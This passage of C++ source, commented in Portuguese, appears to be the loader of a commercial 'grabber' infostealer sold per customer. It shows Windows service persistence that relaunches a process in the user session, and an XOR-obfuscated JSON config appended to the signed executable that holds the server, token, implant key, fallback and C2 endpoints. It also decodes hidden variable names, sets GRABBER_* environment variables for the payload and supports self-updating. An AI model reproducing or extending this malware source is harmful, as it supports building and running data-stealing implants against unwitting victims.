    if (control == SERVICE_CONTROL_STOP || control == SERVICE_CONTROL_SHUTDOWN) {
        if (g_status_handle) {
            g_status.dwCurrentState = SERVICE_STOPPED;
            SetServiceStatus(g_status_handle, &g_status);
        }
        ExitProcess(0);
    }
}

void WINAPI service_main(DWORD, LPWSTR*) {
    const std::wstring servico = naming::service_name();
    g_status_handle = RegisterServiceCtrlHandlerW(servico.c_str(), service_control);
    if (!g_status_handle) return;

    g_status.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    g_status.dwCurrentState = SERVICE_RUNNING;
    g_status.dwControlsAccepted = SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN;
    g_status.dwWin32ExitCode = ERROR_SUCCESS;
    SetServiceStatus(g_status_handle, &g_status);

    // guardiao: mantem o processo do usuario vivo na sessao interativa
    for (;;) {
        launch_in_user_session();
        Sleep(60000);
    }
}

int run_as_service() {
#ifdef STAGE1
    loader_log("run_as_service: detectado por SCM");
#endif
    SERVICE_TABLE_ENTRYW table[2] = {};
    // O nome tem de ser o mesmo que a persistencia criou no SCM, senao o
    // dispatcher devolve 1063 e o servico nao sobe. Antes era constante de
    // frota; agora sai da semente da maquina.
    static std::wstring nome_servico = naming::service_name();
    table[0].lpServiceName = const_cast<LPWSTR>(nome_servico.c_str());
    table[0].lpServiceProc = service_main;
    table[1].lpServiceName = nullptr;
    table[1].lpServiceProc = nullptr;
    StartServiceCtrlDispatcherW(table);
    return 0;
}

}  // namespace

// ---------------------------------------------------------------- config anexada
// O painel gera um .exe por mensalista anexando JSON no fim do proprio arquivo:
//   [exe][json][u32 tamanho][8 bytes "2P2PLAYS"]
// O loader le isso e passa server/token do cliente para o agente por variavel de
// ambiente, antes de mapear o payload. Um .exe por cliente, sem recompilar.
namespace {

std::string json_field(const std::string& json, const char* key) {
    const std::string needle = std::string("\"") + key + "\":";
    size_t at = json.find(needle);
    if (at == std::string::npos) return {};
    at += needle.size();
    while (at < json.size() && (json[at] == ' ' || json[at] == '\t')) ++at;
    if (at >= json.size() || json[at] != '"') return {};
    ++at;
    std::string out;
    while (at < json.size() && json[at] != '"') {
        if (json[at] == '\\' && at + 1 < json.size()) ++at;
        out.push_back(json[at]);
        ++at;
    }
    return out;
}

std::wstring widen_ascii(const std::string& text) {
    if (text.empty()) return {};
    const int need = MultiByteToWideChar(CP_UTF8, 0, text.data(),
                                         static_cast<int>(text.size()), nullptr, 0);
    if (need <= 0) return {};
    std::wstring out(static_cast<size_t>(need), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, text.data(), static_cast<int>(text.size()),
                        out.data(), need);
    return out;
}

bool read_attached_config(std::wstring& server, std::wstring& token,
                          std::wstring& implant_key,
                          std::wstring& fallback,
                          std::wstring& pin,
                          std::wstring& client_pfx,
                          std::wstring& client_pass,
                          std::wstring& c2_endpoints,
                          std::wstring& collect_delay) {
    wchar_t path[MAX_PATH] = {};
    if (GetModuleFileNameW(nullptr, path, MAX_PATH) == 0) return false;
    HANDLE file = CreateFileW(
        path, GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE, nullptr,
        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return false;

    LARGE_INTEGER size = {};
    if (!GetFileSizeEx(file, &size) || size.QuadPart < 12) {
        CloseHandle(file);
        return false;
    }

    // O rodape pode estar antes da tabela de certificado (binario assinado).
    unsigned long long footer_offset = 0;
    if (!pe_tail::find_footer(file, static_cast<unsigned long long>(size.QuadPart),
                              footer_offset) ||
        footer_offset < 4) {
        CloseHandle(file);
        return false;
    }
    unsigned char lenbuf[4] = {};
    LARGE_INTEGER at = {};
    at.QuadPart = static_cast<LONGLONG>(footer_offset);
    DWORD read = 0;
    if (!SetFilePointerEx(file, at, nullptr, FILE_BEGIN) ||
        !ReadFile(file, lenbuf, sizeof(lenbuf), &read, nullptr) || read != 4) {
        CloseHandle(file);
        return false;
    }
    const unsigned int length = static_cast<unsigned int>(lenbuf[0]) |
                                (static_cast<unsigned int>(lenbuf[1]) << 8) |
                                (static_cast<unsigned int>(lenbuf[2]) << 16) |
                                (static_cast<unsigned int>(lenbuf[3]) << 24);
    if (length == 0 || length > 8192 || footer_offset < length) {
        CloseHandle(file);
        return false;
    }
    std::string json(length, '\0');
    at.QuadPart = static_cast<LONGLONG>(footer_offset - length);
    if (!SetFilePointerEx(file, at, nullptr, FILE_BEGIN) ||
        !ReadFile(file, json.data(), length, &read, nullptr) || read != length) {
        CloseHandle(file);
        return false;
    }
    CloseHandle(file);

    xor_config(reinterpret_cast<unsigned char*>(json.data()), json.size());
    server = widen_ascii(json_field(json, "s"));
    token = widen_ascii(json_field(json, "t"));
    implant_key = widen_ascii(json_field(json, "k"));
    fallback = widen_ascii(json_field(json, "s2"));
    pin = widen_ascii(json_field(json, "p"));
    client_pfx = widen_ascii(json_field(json, "c"));
    client_pass = widen_ascii(json_field(json, "w"));
    c2_endpoints = widen_ascii(json_field(json, "e"));
    collect_delay = widen_ascii(json_field(json, "d"));
    return !server.empty() && !token.empty();
}

}  // namespace

int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR cmdline, int) {
    // Modo aplicador do update A/B. O binario que aplica e o ANTIGO, ainda em
    // memoria: ele troca o arquivo, inicia o novo e reverte sem heartbeat.
    if (cmdline && std::wcsstr(cmdline, L"--apply-update")) {
        return self_update_apply_mode() ? 0 : 1;
    }
    std::wstring server;
    std::wstring token;
    std::wstring implant_key;
    std::wstring fallback;
    std::wstring pin;
    std::wstring client_pfx;
    std::wstring client_pass;
    std::wstring c2_endpoints;
    std::wstring collect_delay;
    if (read_attached_config(server, token, implant_key, fallback, pin, client_pfx, client_pass, c2_endpoints, collect_delay)) {
        g_server = server;
        g_token = token;
        g_fallback = fallback;
        SetEnvironmentVariableW(L"GRABBER_CLIENT_PFX", client_pfx.empty() ? nullptr : client_pfx.c_str());
        SetEnvironmentVariableW(L"GRABBER_CLIENT_PASS", client_pass.empty() ? nullptr : client_pass.c_str());
        SetEnvironmentVariableW(L"GRABBER_C2_ENDPOINTS", c2_endpoints.empty() ? nullptr : c2_endpoints.c_str());
#ifdef STAGE1
        if (!client_pfx.empty()) {
            std::string persist_err;
            if (!tls_persist_client_from_env(&persist_err)) {
                loader_log(("client cert: " + persist_err).c_str());
            }
        }
#endif
        // so preenche o que nao veio do ambiente: assim da para sobrescrever
        char names[sizeof(kNamesXor) + 1] = {};
        decode_xor(kNamesXor, sizeof(kNamesXor), names);
        char* server_name = names;
        char* token_name = names + std::strlen(names) + 1;
        const std::wstring wide_server_name = widen_ascii(server_name);
        const std::wstring wide_token_name = widen_ascii(token_name);
        // SEMPRE sobrescreve: no auto-update o processo novo herda o ambiente
        // do antigo (token/secret velhos) e o heartbeat levava 401 "assinatura
        // invalida". A config do proprio EXE e a fonte da verdade.
        SetEnvironmentVariableW(wide_server_name.c_str(), server.c_str());
        SetEnvironmentVariableW(wide_token_name.c_str(), token.c_str());

        if (!implant_key.empty()) {
            SetEnvironmentVariableW(L"GRABBER_IMPLANT_KEY", implant_key.c_str());
        }
        // Atraso configuravel da coleta (rodape 'd'): rede primeiro, coleta
        // depois. Sempre define/limpa para nao herdar do processo pai.
        SetEnvironmentVariableW(L"GRABBER_COLLECT_DELAY_SECONDS",
                                collect_delay.empty() ? nullptr : collect_delay.c_str());
        // Pinning TLS por tenant (rodape 'p'): sempre define/limpa, para o
        // auto-update nao herdar um pin antigo do ambiente do processo pai.
        SetEnvironmentVariableW(L"GRABBER_TLS_PIN", pin.empty() ? nullptr : pin.c_str());
#ifdef STAGE1
        if (!pin.empty()) loader_log("pin: configurado");
#endif
        // HTTPS sem pin usa a validacao normal de cadeia/host do WinHTTP.
        // Pin, quando presente, precisa ser SHA-256 valido em 64 hex.
#ifdef STAGE1
        if (!pin.empty() && !pin_is_hex64(pin)) {
            loader_log("pin: invalido (HTTPS recusado)");
            return 1;
        }
#endif
    }
    if (started_by_scm()) return run_as_service();
    return run_direct();
}
